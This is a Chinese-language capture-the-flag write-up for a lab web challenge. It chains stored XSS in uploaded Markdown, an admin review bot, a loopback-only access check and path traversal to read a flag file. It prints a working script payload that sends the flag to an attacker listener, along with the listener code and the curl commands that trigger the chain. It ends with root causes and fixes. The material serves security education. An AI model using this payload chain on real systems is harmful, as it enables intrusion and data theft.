# Blind Review — Writeup

## 目标与环境

本题是 Web-only 练习。从靶机初始状态开始，使用公开 Markdown 上传与分享功能，观察 Contact 审阅流程，并验证管理员浏览器与普通访客之间的访问边界。最终目标是通过真实浏览器执行和文件读取缺陷取得 Web Flag；不涉及 Linux Root 或 SSH 登录。

以下命令在攻击沙箱执行。将目标地址替换为当前实例分配的地址：

~~~bash
$ export TARGET="http://<TARGET_IP>:8080"
$ curl -i "$TARGET/index.php"
~~~

首页提供 Markdown 上传、About 和 Contact 页面。先确认普通访客无法直接访问消息读取页面：

~~~bash
$ curl -i "$TARGET/messages.php"
~~~

预期响应为 HTTP 403 Forbidden。这是应用的 Loopback 限制：messages.php 只接受来源地址为 127.0.0.1 或 ::1 的请求。

## 上传并分享 Markdown

先创建一份普通 Markdown 文档，确认上传功能和分享页面的正常行为：

~~~bash
$ printf '# Review note\n\nThis is a normal Markdown document.\n' > note.md
$ curl -sS -F 'file=@note.md;type=text/markdown' "$TARGET/visualizer.php" -o preview.html
$ grep -oE '/visualizer\.php\?link_share=[a-zA-Z0-9_.-]+\.md' preview.html
~~~

上传处理程序会将文件保存到 uploads 目录，并生成随机文件名。预览页面会显示带有 link_share 参数的分享地址。保存这个路径：

~~~bash
$ export SHARE_PATH="$(grep -oE '/visualizer\.php\?link_share=[a-zA-Z0-9_.-]+\.md' preview.html | head -n 1)"
$ printf '%s\n' "$SHARE_PATH"
$ curl -i "$TARGET$SHARE_PATH"
~~~

确认分享页面能够重新打开刚才上传的文档。Python-Markdown 3.7 在当前配置下保留原始 HTML；应用没有对渲染结果进行 HTML Sanitization。

## 准备接收浏览器回传

管理员 Chromium 在靶机容器内运行。要接收浏览器读取到的内容，需要准备一个从靶机网络可达的 HTTP 接收端。优先使用攻击沙箱在 Lab VPN/内网中的地址，不要使用无法从靶机访问的本地回环地址。

~~~bash
$ ip -4 addr show tun0
~~~

如果环境使用其他 VPN 接口，使用该接口地址；也可以通过到目标的路由查看攻击端出接口：

~~~bash
$ ip route get <TARGET_IP>
~~~

先在运行监听程序的终端中设置攻击沙箱在 Lab VPN/内网中可达的地址。不要使用公网地址，也不要绑定到 0.0.0.0；下面的监听程序只绑定到这个内网 IP，并仅接受 /browser-proof 路径：

~~~bash
$ export CALLBACK_IP="<ATTACKBOX_VPN_IP>"
~~~

~~~bash
$ cat > listener.py <<'PY'
import os
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlsplit, parse_qs

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urlsplit(self.path)
        values = parse_qs(parsed.query)
        if parsed.path == "/browser-proof":
            value = values.get("flag", [""])[0]
            print("Browser callback:", value, flush=True)
        self.send_response(204)
        self.end_headers()

    def log_message(self, *_):
        pass

HTTPServer((os.environ["CALLBACK_IP"], 9090), Handler).serve_forever()
PY
$ python3 listener.py
~~~

如果上传与 Contact 请求在另一个终端执行，也在该终端设置相同的 CALLBACK_IP：

~~~bash
$ export CALLBACK_IP="<ATTACKBOX_VPN_IP>"
~~~

确保靶机能够通过 Lab VPN/内网路由访问该 IP 的 9090/TCP，并由 ACL/主机防火墙限制来源；不要在公网接口开放此监听端口。

## 构造 Stored XSS

创建包含原始 HTML 的 Markdown 文档。脚本在打开分享页面的浏览器中请求 messages.php，再把响应中的 Flag 发送到攻击沙箱的接收端：

~~~bash
$ cat > xss.md <<'MD'
# Shared review document

<script>
fetch("/messages.php?file=../../../opt/alert/private/web-flag.txt")
  .then(response => response.text())
  .then(body => {
    const match = body.match(/TTP\{[a-z2-7]{16}\}/);
    if (match) {
      fetch("http://CALLBACK_IP:9090/browser-proof?flag=" + encodeURIComponent(match[0]));
    }
  });
</script>
MD
$ sed -i "s/CALLBACK_IP/$CALLBACK_IP/g" xss.md
$ curl -sS -F 'file=@xss.md;type=text/markdown' "$TARGET/visualizer.php" -o xss-preview.html
$ export SHARE_PATH="$(grep -oE '/visualizer\.php\?link_share=[a-zA-Z0-9_.-]+\.md' xss-preview.html | head -n 1)"
$ printf '%s\n' "$SHARE_PATH"
$ curl -i "$TARGET$SHARE_PATH"
~~~

这里的关键不是 Markdown 语法本身，而是渲染器允许原始 HTML 进入页面。脚本只有在真实浏览器中打开分享页面时才会执行。普通 curl 请求只能取得 HTML，不能代替浏览器执行 JavaScript。

## 触发管理员审阅

Contact 表单会将消息保存到靶机的 messages 目录，并向本地队列写入审阅任务。Bot 从消息中识别受支持的分享链接，再使用真实 Chromium 打开该分享页面。

提交包含分享地址的消息：

~~~bash
$ curl -i -X POST "$TARGET/contact.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'email=reviewer@example.com' \
  --data-urlencode "message=Please review http://alert.htb$SHARE_PATH"
~~~

应用应返回 HTTP 303，并跳转到 Contact 页面。这里的 alert.htb 是 Bot 链接识别规则接受的主机名；Bot 实际打开时只提取 URL 的路径和查询参数，再访问靶机内部的 127.0.0.1:8080，因此不要求攻击沙箱解析该主机名。

等待管理员审阅。Bot 每秒检查队列，打开分享页面后，页面脚本会在管理员浏览器上下文中执行。

## 理解 Loopback 与 Path Traversal 的组合

messages.php 的访问控制只检查 HTTP 请求的 REMOTE_ADDR 是否为 127.0.0.1 或 ::1。普通玩家的直接请求来自 VPN/容器网络地址，因此得到 403；管理员 Chromium 由靶机本地启动，访问同一服务时连接到 127.0.0.1，能够通过这项检查。

通过检查后，messages.php 将 file 参数直接拼接到消息目录，再调用 file_get_contents。程序没有规范化路径或限制最终文件必须位于消息目录，因此相对路径中的 ../ 可以越过原目录并读取 Web Flag 文件。

这两个缺陷承担不同职责：Stored XSS 让攻击者控制管理员浏览器中的脚本；Loopback 检查提供了访问位置限制；Path Traversal 则突破消息目录的文件范围。管理员浏览器把读取结果发送到攻击者控制的接收端，完成数据回传。

## 获取 Flag

回到运行 listener.py 的终端。管理员浏览器成功完成审阅后，接收端会打印类似以下格式的结果：

~~~text
Browser callback: TTP{...}
~~~

提交本次实例实际回传的完整 Flag。上面的 TTP{...} 仅为格式示例，不是可提交的固定答案。

## 漏洞原因与修复

- Markdown 上传后的原始 HTML 未经过 HTML Sanitization，导致存储型 XSS。
- 管理员 Bot 使用高信任浏览器打开用户控制的分享内容，使跨用户脚本在管理员浏览器上下文中执行。
- messages.php 将 Loopback 来源检查当作唯一访问控制。浏览器本身位于本机，因此该检查无法隔离管理员浏览器中的恶意脚本。
- 文件读取逻辑直接拼接用户可控路径，缺少 canonical path 校验与目录边界检查。

修复时应对 Markdown 渲染结果进行可靠的 HTML Sanitization，或禁用原始 HTML；将管理员审阅与敏感应用隔离到独立浏览器上下文/独立站点；不要把 Loopback 来源作为唯一授权机制；对文件路径执行规范化并确认最终路径仍位于允许目录内，优先使用固定 ID 映射文件而不是接受任意路径。

## 参考资料

- 0xdf，HTB: Alert（2025-03-22）：https://0xdf.gitlab.io/2025/03/22/htb-alert.html
- Python-Markdown 文档：https://python-markdown.github.io/
- PHP file_get_contents：https://www.php.net/manual/en/function.file-get-contents.php
- OWASP Cross Site Scripting Prevention Cheat Sheet：https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- OWASP Path Traversal：https://owasp.org/www-community/attacks/Path_Traversal
